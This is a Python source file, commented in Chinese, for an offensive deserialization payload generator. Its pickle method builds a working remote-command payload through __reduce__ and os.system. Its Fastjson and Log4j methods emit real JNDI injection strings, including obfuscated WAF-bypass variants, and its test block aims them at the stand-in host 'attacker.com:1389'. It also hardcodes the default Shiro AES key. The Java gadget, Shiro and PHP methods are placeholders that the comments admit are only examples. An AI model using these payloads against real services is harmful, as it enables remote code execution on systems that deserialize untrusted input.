"""
Deserialization Payload Generator
生成反序列化payload
"""

from typing import List
import base64


class DeserializationPayloadGenerator:
    """反序列化Payload生成器"""
    
    def generate_java_gadget(self, gadget_type: str, command: str) -> str:
        """
        生成Java反序列化gadget
        
        Args:
            gadget_type: Gadget类型 (commons-collections, spring, shiro)
            command: 要执行的命令
        
        Returns:
            Base64编码的payload
        """
        # 注意：这里只是示例，实际需要使用ysoserial等工具生成
        if gadget_type == 'commons-collections':
            # Commons Collections gadget
            payload_template = f"CommonsCollections1:{command}"
        elif gadget_type == 'spring':
            # Spring gadget
            payload_template = f"Spring1:{command}"
        elif gadget_type == 'shiro':
            # Shiro gadget
            payload_template = f"Shiro:{command}"
        else:
            payload_template = f"Generic:{command}"
        
        # 实际应该使用ysoserial生成真实的序列化对象
        # 这里只是示例
        return base64.b64encode(payload_template.encode()).decode()
    
    def generate_php_unserialize(self, command: str) -> str:
        """
        生成PHP反序列化payload
        
        Args:
            command: 要执行的命令
        
        Returns:
            PHP序列化payload
        """
        # PHP对象注入
        payloads = []
        
        # 简单的命令执行
        payload1 = f'O:8:"stdClass":1:{{s:4:"exec";s:{len(command)}:"{command}";}}'
        payloads.append(payload1)
        
        # 使用__destruct魔术方法
        payload2 = f'O:4:"Evil":1:{{s:3:"cmd";s:{len(command)}:"{command}";}}'
        payloads.append(payload2)
        
        return payloads[0]
    
    def generate_python_pickle(self, command: str) -> str:
        """
        生成Python pickle payload
        
        Args:
            command: 要执行的命令
        
        Returns:
            Base64编码的pickle payload
        """
        # Python pickle反序列化
        # 使用__reduce__方法执行命令
        import pickle
        
        class Evil:
            def __reduce__(self):
                import os
                return (os.system, (command,))
        
        payload = pickle.dumps(Evil())
        return base64.b64encode(payload).decode()
    
    def generate_shiro_remember_me(self, command: str, key: str = 'kPH+bIxk5D2deZiIxcaaaA==') -> str:
        """
        生成Shiro RememberMe payload
        
        Args:
            command: 要执行的命令
            key: AES密钥
        
        Returns:
            加密后的payload
        """
        # Shiro RememberMe反序列化
        # 1. 生成gadget
        # 2. AES加密
        # 3. Base64编码
        
        # 注意：这里只是示例，实际需要使用shiro_attack等工具
        payload_template = f"ShiroRememberMe:{command}:key={key}"
        return base64.b64encode(payload_template.encode()).decode()
    
    def generate_fastjson_payload(self, command: str, jndi_url: str) -> str:
        """
        生成Fastjson反序列化payload
        
        Args:
            command: 要执行的命令
            jndi_url: JNDI URL
        
        Returns:
            JSON payload
        """
        # Fastjson反序列化
        payloads = []
        
        # 基础payload
        payload1 = f'''{{
    "@type":"com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName":"{jndi_url}",
    "autoCommit":true
}}'''
        payloads.append(payload1)
        
        # 绕过autoType
        payload2 = f'''{{
    "@type":"java.lang.Class",
    "val":"com.sun.rowset.JdbcRowSetImpl"
}}'''
        payloads.append(payload2)
        
        return payloads[0]
    
    def generate_log4j_jndi(self, jndi_url: str) -> List[str]:
        """
        生成Log4j JNDI注入payload
        
        Args:
            jndi_url: JNDI URL
        
        Returns:
            Payload列表
        """
        payloads = []
        
        # 基础payload
        payloads.append(f"${{jndi:ldap://{jndi_url}/Exploit}}")
        payloads.append(f"${{jndi:rmi://{jndi_url}/Exploit}}")
        payloads.append(f"${{jndi:dns://{jndi_url}/Exploit}}")
        
        # 绕过payload
        payloads.append(f"${{jndi:ldap://{jndi_url}/a}}")
        payloads.append(f"${{${{::-j}}ndi:ldap://{jndi_url}/Exploit}}")
        payloads.append(f"${{${{lower:j}}ndi:ldap://{jndi_url}/Exploit}}")
        payloads.append(f"${{${{upper:j}}ndi:ldap://{jndi_url}/Exploit}}")
        
        # 嵌套payload
        payloads.append(f"${{${{::-j}}${{::-n}}${{::-d}}${{::-i}}:ldap://{jndi_url}/Exploit}}")
        
        return payloads


# 测试代码
if __name__ == '__main__':
    generator = DeserializationPayloadGenerator()
    
    print("=== Java Gadget ===")
    java_payload = generator.generate_java_gadget('commons-collections', 'whoami')
    print(java_payload)
    
    print("\n=== PHP Unserialize ===")
    php_payload = generator.generate_php_unserialize('whoami')
    print(php_payload)
    
    print("\n=== Python Pickle ===")
    python_payload = generator.generate_python_pickle('whoami')
    print(python_payload[:100] + '...')
    
    print("\n=== Log4j JNDI ===")
    log4j_payloads = generator.generate_log4j_jndi('attacker.com:1389')
    for i, payload in enumerate(log4j_payloads[:5], 1):
        print(f"{i}. {payload}")
    
    print("\n✅ Deserialization Payload Generator测试完成！")
